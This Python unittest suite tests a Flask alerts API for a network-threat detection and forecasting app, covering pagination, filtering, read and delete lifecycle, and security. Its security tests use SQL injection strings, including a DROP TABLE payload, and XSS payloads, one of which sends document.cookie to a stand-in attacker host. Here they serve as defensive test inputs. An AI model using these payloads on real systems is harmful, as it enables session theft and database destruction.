"""
Phase 7.5.4 Alerts Integration & Edge-Case Verification Suite
Comprehensive tests covering:
1. Real API-to-Database integration in isolated SQLite environment.
2. Pagination boundaries, sorting, and multi-dimensional filtering.
3. Single read, mark-all-read, and permanent deletion lifecycle.
4. Dynamic unread count consistency and global KPI fidelity.
5. Presentation candor: detection vs lookahead forecasting, score candor, frozen threshold = 0.12.
6. Security: SQL injection prevention, XSS payload safety, invalid inputs, edge-case handling.
"""

import os
import sys
import unittest
import tempfile
import sqlite3
import json

sys.path.insert(0, os.path.abspath("."))
from src.app import create_app
from src.config import TestingConfig
from src.database.db import (
    init_db,
    get_db_connection,
    create_system_alert,
    get_alerts,
    get_unread_alert_counts,
    mark_alert_read,
    mark_all_alerts_read,
    delete_alert,
)
from src.app.alert_service import AlertService


class TestAlertsIntegrationVerification(unittest.TestCase):
    """Exhaustive API-to-DB integration test using an isolated temporary SQLite database."""

    def setUp(self):
        self.temp_db_fd, self.temp_db_path = tempfile.mkstemp(suffix=".db")
        init_db(self.temp_db_path)

        # Create isolated Flask app configured to use this temp DB
        class IsolatedTestConfig(TestingConfig):
            DATABASE = self.temp_db_path
            TESTING = True

        self.app = create_app(IsolatedTestConfig)
        self.client = self.app.test_client()

    def tearDown(self):
        try:
            os.close(self.temp_db_fd)
            if os.path.exists(self.temp_db_path):
                os.remove(self.temp_db_path)
        except OSError:
            pass

    def _insert_alert(
        self,
        alert_id,
        source_subsystem,
        alert_type,
        severity,
        title,
        description,
        attack_type="N/A",
        session_id=None,
        model_decision_score=None,
        threshold=None,
        fingerprint=None,
        is_read=0,
        timestamp=None
    ):
        data = {
            "alert_id": alert_id,
            "source_subsystem": source_subsystem,
            "alert_type": alert_type,
            "severity": severity,
            "title": title,
            "description": description,
            "attack_type": attack_type,
            "session_id": session_id,
            "model_decision_score": model_decision_score,
            "threshold": threshold,
            "dedup_fingerprint": fingerprint or f"fp_{alert_id}",
            "is_read": is_read
        }
        if timestamp:
            data["timestamp"] = timestamp
        return create_system_alert(data, db_path=self.temp_db_path)

    # =========================================================================
    # 1. Real API-to-Database Lifecycle & Empty State
    # =========================================================================

    def test_empty_database_returns_valid_empty_state(self):
        """Verify GET /api/alerts and /api/alerts/unread-count on empty database."""
        resp = self.client.get("/api/alerts")
        self.assertEqual(resp.status_code, 200)
        data = resp.get_json()
        self.assertEqual(data["status"], "success")
        self.assertEqual(data["records"], [])
        self.assertEqual(data["total_records"], 0)
        self.assertEqual(data["total_pages"], 1)
        self.assertEqual(data["unread_count"], 0)

        # Unread count endpoint
        u_resp = self.client.get("/api/alerts/unread-count")
        self.assertEqual(u_resp.status_code, 200)
        u_data = u_resp.get_json()
        self.assertEqual(u_data["unread_count"], 0)
        self.assertEqual(u_data["critical_unread"], 0)
        self.assertEqual(u_data["warning_unread"], 0)
        self.assertEqual(u_data["info_unread"], 0)

    def test_create_and_retrieve_detection_and_forecasting_alerts(self):
        """Verify alerts created via service are stored in DB and retrievable via API."""
        # 1. Insert Detection Burst Alert
        det_id = self._insert_alert(
            alert_id="alt_det_test01",
            source_subsystem="DETECTION",
            alert_type="DETECTION_BURST_CRITICAL",
            severity="CRITICAL",
            title="Critical Infiltration Detected: 12 Flows",
            description="High-volume Infiltration attack detected in batch.",
            attack_type="Infiltration",
            session_id="det_sess_abc123",
            model_decision_score=None,
            threshold=None,
            fingerprint="fp_det_001",
        )
        self.assertEqual(det_id, "alt_det_test01")

        # 2. Insert Forecasting Lookahead Alert
        fc_id = self._insert_alert(
            alert_id="alt_fc_test02",
            source_subsystem="FORECASTING",
            alert_type="FORECASTING_LOOKAHEAD_POSITIVE_WINDOW",
            severity="WARNING",
            title="Temporal Threat Lookahead: Window #4",
            description="Model forecast indicates positive attack window for upcoming 60s horizon W(t+1).",
            attack_type="DDoS",
            session_id="fc_sess_xyz789",
            model_decision_score=0.2850,
            threshold=0.12,
            fingerprint="fp_fc_002",
        )
        self.assertEqual(fc_id, "alt_fc_test02")

        # 3. Retrieve via GET /api/alerts
        resp = self.client.get("/api/alerts")
        self.assertEqual(resp.status_code, 200)
        data = resp.get_json()
        self.assertEqual(data["total_records"], 2)
        self.assertEqual(data["unread_count"], 2)
        self.assertEqual(len(data["records"]), 2)

        # Check schemas and field names
        rec0 = data["records"][0]
        self.assertIn("alert_id", rec0)
        self.assertIn("timestamp", rec0)
        self.assertIn("source_subsystem", rec0)
        self.assertIn("severity", rec0)
        self.assertIn("title", rec0)
        self.assertIn("description", rec0)
        self.assertIn("attack_type", rec0)
        self.assertIn("session_id", rec0)
        self.assertIn("model_decision_score", rec0)
        self.assertIn("threshold", rec0)
        self.assertIn("is_read", rec0)
        self.assertIn("resolved", rec0)

    # =========================================================================
    # 2. Pagination Boundaries and Sorting
    # =========================================================================

    def test_pagination_bounds_and_records(self):
        """Verify pagination slices, page limits, and chronological ordering."""
        # Insert 5 alerts with staggered timestamps
        for i in range(1, 6):
            self._insert_alert(
                alert_id=f"alt_det_00{i}",
                source_subsystem="DETECTION",
                alert_type="DETECTION_THREAT",
                severity="WARNING" if i % 2 == 0 else "CRITICAL",
                title=f"Alert #{i}",
                description=f"Description #{i}",
                attack_type="PortScan",
                session_id=f"det_sess_{i}",
                fingerprint=f"fp_det_{i}",
                timestamp=f"2026-11-24T10:0{i}:00",
            )

        # Request page 1 with limit 2
        r1 = self.client.get("/api/alerts?page=1&limit=2")
        self.assertEqual(r1.status_code, 200)
        d1 = r1.get_json()
        self.assertEqual(d1["page"], 1)
        self.assertEqual(d1["page_size"], 2)
        self.assertEqual(d1["total_records"], 5)
        self.assertEqual(d1["total_pages"], 3)
        self.assertEqual(len(d1["records"]), 2)
        # Newest first: alert #5 then #4
        self.assertEqual(d1["records"][0]["alert_id"], "alt_det_005")
        self.assertEqual(d1["records"][1]["alert_id"], "alt_det_004")

        # Request page 3 with limit 2 (last page, 1 item)
        r3 = self.client.get("/api/alerts?page=3&limit=2")
        d3 = r3.get_json()
        self.assertEqual(d3["page"], 3)
        self.assertEqual(len(d3["records"]), 1)
        self.assertEqual(d3["records"][0]["alert_id"], "alt_det_001")

        # Out-of-bounds page > total_pages returns empty records list
        r4 = self.client.get("/api/alerts?page=10&limit=2")
        d4 = r4.get_json()
        self.assertEqual(len(d4["records"]), 0)
        self.assertEqual(d4["total_records"], 5)

    # =========================================================================
    # 3. Multi-Dimensional Filtering
    # =========================================================================

    def test_multidimensional_filtering(self):
        """Verify severity, subsystem, and status filters return precise subsets."""
        self._insert_alert("alt_1", "DETECTION", "RULE", "CRITICAL", "A1", "D1", "DDoS", fingerprint="f1")
        self._insert_alert("alt_2", "FORECASTING", "RULE", "WARNING", "A2", "D2", "PortScan", fingerprint="f2")
        self._insert_alert("alt_3", "SYSTEM", "RULE", "INFO", "A3", "D3", "N/A", fingerprint="f3")
        self._insert_alert("alt_4", "FORECASTING", "RULE", "CRITICAL", "A4", "D4", "Infiltration", is_read=1, fingerprint="f4")

        # Filter: severity=CRITICAL -> 2 records (alt_1, alt_4)
        r_crit = self.client.get("/api/alerts?severity=CRITICAL")
        d_crit = r_crit.get_json()
        self.assertEqual(d_crit["total_records"], 2)
        self.assertEqual({r["alert_id"] for r in d_crit["records"]}, {"alt_1", "alt_4"})

        # Filter: subsystem=FORECASTING -> 2 records (alt_2, alt_4)
        r_fc = self.client.get("/api/alerts?subsystem=FORECASTING")
        d_fc = r_fc.get_json()
        self.assertEqual(d_fc["total_records"], 2)
        self.assertEqual({r["alert_id"] for r in d_fc["records"]}, {"alt_2", "alt_4"})

        # Filter: status=READ_ONLY -> 1 record (alt_4)
        r_read = self.client.get("/api/alerts?status=READ_ONLY")
        d_read = r_read.get_json()
        self.assertEqual(d_read["total_records"], 1)
        self.assertEqual(d_read["records"][0]["alert_id"], "alt_4")

        # Filter: status=UNREAD_ONLY -> 3 records (alt_1, alt_2, alt_3)
        r_unread = self.client.get("/api/alerts?status=UNREAD_ONLY")
        d_unread = r_unread.get_json()
        self.assertEqual(d_unread["total_records"], 3)

        # Compound filter: subsystem=FORECASTING & severity=CRITICAL -> 1 record (alt_4)
        r_comp = self.client.get("/api/alerts?subsystem=FORECASTING&severity=CRITICAL")
        d_comp = r_comp.get_json()
        self.assertEqual(d_comp["total_records"], 1)
        self.assertEqual(d_comp["records"][0]["alert_id"], "alt_4")

    # =========================================================================
    # 4. Mark Read, Mark-All-Read, and Deletion Lifecycle
    # =========================================================================

    def test_mark_read_and_unread_counts_consistency(self):
        """Verify PATCH /api/alerts/<id>/read updates database and unread count."""
        self._insert_alert("alt_det_10000001", "DETECTION", "RULE", "CRITICAL", "Crit Alert", "Desc", fingerprint="fp_10")
        self._insert_alert("alt_fc_20000002", "FORECASTING", "RULE", "WARNING", "Warn Alert", "Desc", fingerprint="fp_20")

        # Initial unread count
        u1 = self.client.get("/api/alerts/unread-count").get_json()
        self.assertEqual(u1["unread_count"], 2)
        self.assertEqual(u1["critical_unread"], 1)
        self.assertEqual(u1["warning_unread"], 1)

        # Mark alt_det_10000001 as read
        resp = self.client.patch("/api/alerts/alt_det_10000001/read")
        self.assertEqual(resp.status_code, 200)
        self.assertEqual(resp.get_json()["is_read"], 1)

        # Verify DB directly
        conn = get_db_connection(self.temp_db_path)
        row = conn.execute("SELECT is_read FROM system_alerts WHERE alert_id = 'alt_det_10000001'").fetchone()
        self.assertEqual(row["is_read"], 1)
        conn.close()

        # Unread count must now reflect 1 total, 0 critical, 1 warning
        u2 = self.client.get("/api/alerts/unread-count").get_json()
        self.assertEqual(u2["unread_count"], 1)
        self.assertEqual(u2["critical_unread"], 0)
        self.assertEqual(u2["warning_unread"], 1)

        # Idempotent repeat call succeeds without side effects
        resp_idem = self.client.patch("/api/alerts/alt_det_10000001/read")
        self.assertEqual(resp_idem.status_code, 200)

    def test_mark_all_alerts_read_by_subsystem_and_all(self):
        """Verify POST /api/alerts/mark-all-read with subsystem targeting."""
        self._insert_alert("alt_det_aaaa0001", "DETECTION", "RULE", "CRITICAL", "A", "D", fingerprint="f_a")
        self._insert_alert("alt_det_bbbb0002", "DETECTION", "RULE", "WARNING", "B", "D", fingerprint="f_b")
        self._insert_alert("alt_fc_cccc0003", "FORECASTING", "RULE", "WARNING", "C", "D", fingerprint="f_c")

        # Mark only DETECTION as read
        r_det = self.client.post("/api/alerts/mark-all-read", json={"subsystem": "DETECTION"})
        self.assertEqual(r_det.status_code, 200)
        self.assertEqual(r_det.get_json()["updated_count"], 2)

        # Remaining unread: only alt_fc_cccc0003
        u = self.client.get("/api/alerts/unread-count").get_json()
        self.assertEqual(u["unread_count"], 1)
        self.assertEqual(u["warning_unread"], 1)

        # Mark ALL remaining as read
        r_all = self.client.post("/api/alerts/mark-all-read", json={"subsystem": "ALL"})
        self.assertEqual(r_all.status_code, 200)
        self.assertEqual(r_all.get_json()["updated_count"], 1)

        # Unread is now 0
        u_final = self.client.get("/api/alerts/unread-count").get_json()
        self.assertEqual(u_final["unread_count"], 0)

    def test_delete_alert_removes_from_database(self):
        """Verify DELETE /api/alerts/<id> permanently purges record and updates counters."""
        self._insert_alert("alt_det_deadbeef", "DETECTION", "RULE", "CRITICAL", "To Delete", "Desc", fingerprint="f_del")

        u1 = self.client.get("/api/alerts/unread-count").get_json()
        self.assertEqual(u1["unread_count"], 1)

        del_resp = self.client.delete("/api/alerts/alt_det_deadbeef")
        self.assertEqual(del_resp.status_code, 200)
        self.assertEqual(del_resp.get_json()["alert_id"], "alt_det_deadbeef")

        # Direct DB check
        conn = get_db_connection(self.temp_db_path)
        row = conn.execute("SELECT * FROM system_alerts WHERE alert_id = 'alt_det_deadbeef'").fetchone()
        self.assertIsNone(row)
        conn.close()

        # Unread count decremented
        u2 = self.client.get("/api/alerts/unread-count").get_json()
        self.assertEqual(u2["unread_count"], 0)

        # Repeat delete returns 404
        del_again = self.client.delete("/api/alerts/alt_det_deadbeef")
        self.assertEqual(del_again.status_code, 404)

    # =========================================================================
    # 5. Presentation Candor & Scientific Integrity
    # =========================================================================

    def test_presentation_candor_and_score_labeling(self):
        """Verify score candor and distinction between detection and forecasting."""
        # 1. Detection alert: Observed threat, score is None
        self._insert_alert(
            "alt_det_candor",
            "DETECTION",
            "DETECTION_BURST_CRITICAL",
            "CRITICAL",
            "Observed Infiltration Flows",
            "Observed 10 malicious flows in analyzed batch.",
            attack_type="Infiltration",
            model_decision_score=None,
            threshold=None,
            fingerprint="fp_c1",
        )

        # 2. Forecasting alert: Lookahead W(t+1), score is tree votes, threshold = 0.12
        self._insert_alert(
            "alt_fc_candor",
            "FORECASTING",
            "FORECASTING_LOOKAHEAD_POSITIVE_WINDOW",
            "WARNING",
            "Temporal Threat Lookahead: Window #2",
            "Forecast for upcoming 60-second window W(t+1) exceeded decision threshold.",
            attack_type="DDoS",
            model_decision_score=0.3456,
            threshold=0.12,
            fingerprint="fp_c2",
        )

        resp = self.client.get("/api/alerts")
        records = resp.get_json()["records"]

        fc_rec = next(r for r in records if r["alert_id"] == "alt_fc_candor")
        det_rec = next(r for r in records if r["alert_id"] == "alt_det_candor")

        # Forecasting score checks
        self.assertAlmostEqual(fc_rec["model_decision_score"], 0.3456, places=4)
        self.assertAlmostEqual(fc_rec["threshold"], 0.12, places=2)
        self.assertIn("W(t+1)", fc_rec["description"])
        self.assertNotIn("observed attack", fc_rec["description"].lower())

        # Detection score checks
        self.assertIsNone(det_rec["model_decision_score"])
        self.assertIsNone(det_rec["threshold"])
        self.assertIn("observed", det_rec["description"].lower())

    # =========================================================================
    # 6. Security: SQL Injection, XSS Payloads, and Input Validation
    # =========================================================================

    def test_sql_injection_resilience(self):
        """Verify SQL injection payloads in filters and parameters are safely handled."""
        sqli_payloads = [
            "' OR '1'='1",
            "'; DROP TABLE system_alerts; --",
            "1 UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,12,13,14,15 --",
        ]
        for payload in sqli_payloads:
            # Query parameter injection
            resp = self.client.get(f"/api/alerts?status={payload}")
            self.assertEqual(resp.status_code, 400, f"Payload '{payload}' must be rejected with 400")

            resp_sev = self.client.get(f"/api/alerts?severity={payload}")
            self.assertEqual(resp_sev.status_code, 400)

            resp_sub = self.client.get(f"/api/alerts?subsystem={payload}")
            self.assertEqual(resp_sub.status_code, 400)

        # Database must remain intact
        conn = get_db_connection(self.temp_db_path)
        tables = conn.execute("SELECT name FROM sqlite_master WHERE type='table' AND name='system_alerts'").fetchall()
        self.assertEqual(len(tables), 1, "system_alerts table must survive injection attempts")
        conn.close()

    def test_xss_payloads_in_alert_fields(self):
        """Verify XSS payloads in title, description, attack type, and session ID are stored safely and returned encoded."""
        xss_title = '<script>alert("xss")</script>'
        xss_desc = '<img src=x onerror=fetch("http://attacker.com/"+document.cookie)>'
        xss_attack = '<svg/onload=alert(1)>'
        xss_sess = '"><script>alert(document.domain)</script>'

        self._insert_alert(
            "alt_xss_01",
            "DETECTION",
            "RULE_XSS",
            "CRITICAL",
            title=xss_title,
            description=xss_desc,
            attack_type=xss_attack,
            session_id=xss_sess,
            fingerprint="fp_xss_01",
        )

        resp = self.client.get("/api/alerts")
        self.assertEqual(resp.status_code, 200)
        self.assertEqual(resp.headers["Content-Type"], "application/json")

        rec = resp.get_json()["records"][0]
        # Text stored as literal string
        self.assertEqual(rec["title"], xss_title)
        self.assertEqual(rec["description"], xss_desc)
        self.assertEqual(rec["attack_type"], xss_attack)
        self.assertEqual(rec["session_id"], xss_sess)

    def test_validation_bounds_and_error_handling(self):
        """Verify bounds checking on page, limit, and ID formatting."""
        # Negative / zero page
        self.assertEqual(self.client.get("/api/alerts?page=0").status_code, 400)
        self.assertEqual(self.client.get("/api/alerts?page=-5").status_code, 400)
        self.assertEqual(self.client.get("/api/alerts?page=abc").status_code, 400)

        # Limit out of bounds
        self.assertEqual(self.client.get("/api/alerts?limit=0").status_code, 400)
        self.assertEqual(self.client.get("/api/alerts?limit=101").status_code, 400)
        self.assertEqual(self.client.get("/api/alerts?limit=xyz").status_code, 400)

        # Invalid alert_id format for read and delete
        bad_ids = ["not_valid", "alt_xxx_12345678", "alt_det_xyz12345", "alt_det_123"]
        for bad_id in bad_ids:
            self.assertEqual(self.client.patch(f"/api/alerts/{bad_id}/read").status_code, 400)
            self.assertEqual(self.client.delete(f"/api/alerts/{bad_id}").status_code, 400)

        # Valid format but nonexistent ID returns 404
        nonexistent = "alt_det_0123456789abcdef"
        self.assertEqual(self.client.patch(f"/api/alerts/{nonexistent}/read").status_code, 404)
        self.assertEqual(self.client.delete(f"/api/alerts/{nonexistent}").status_code, 404)


if __name__ == "__main__":
    unittest.main()
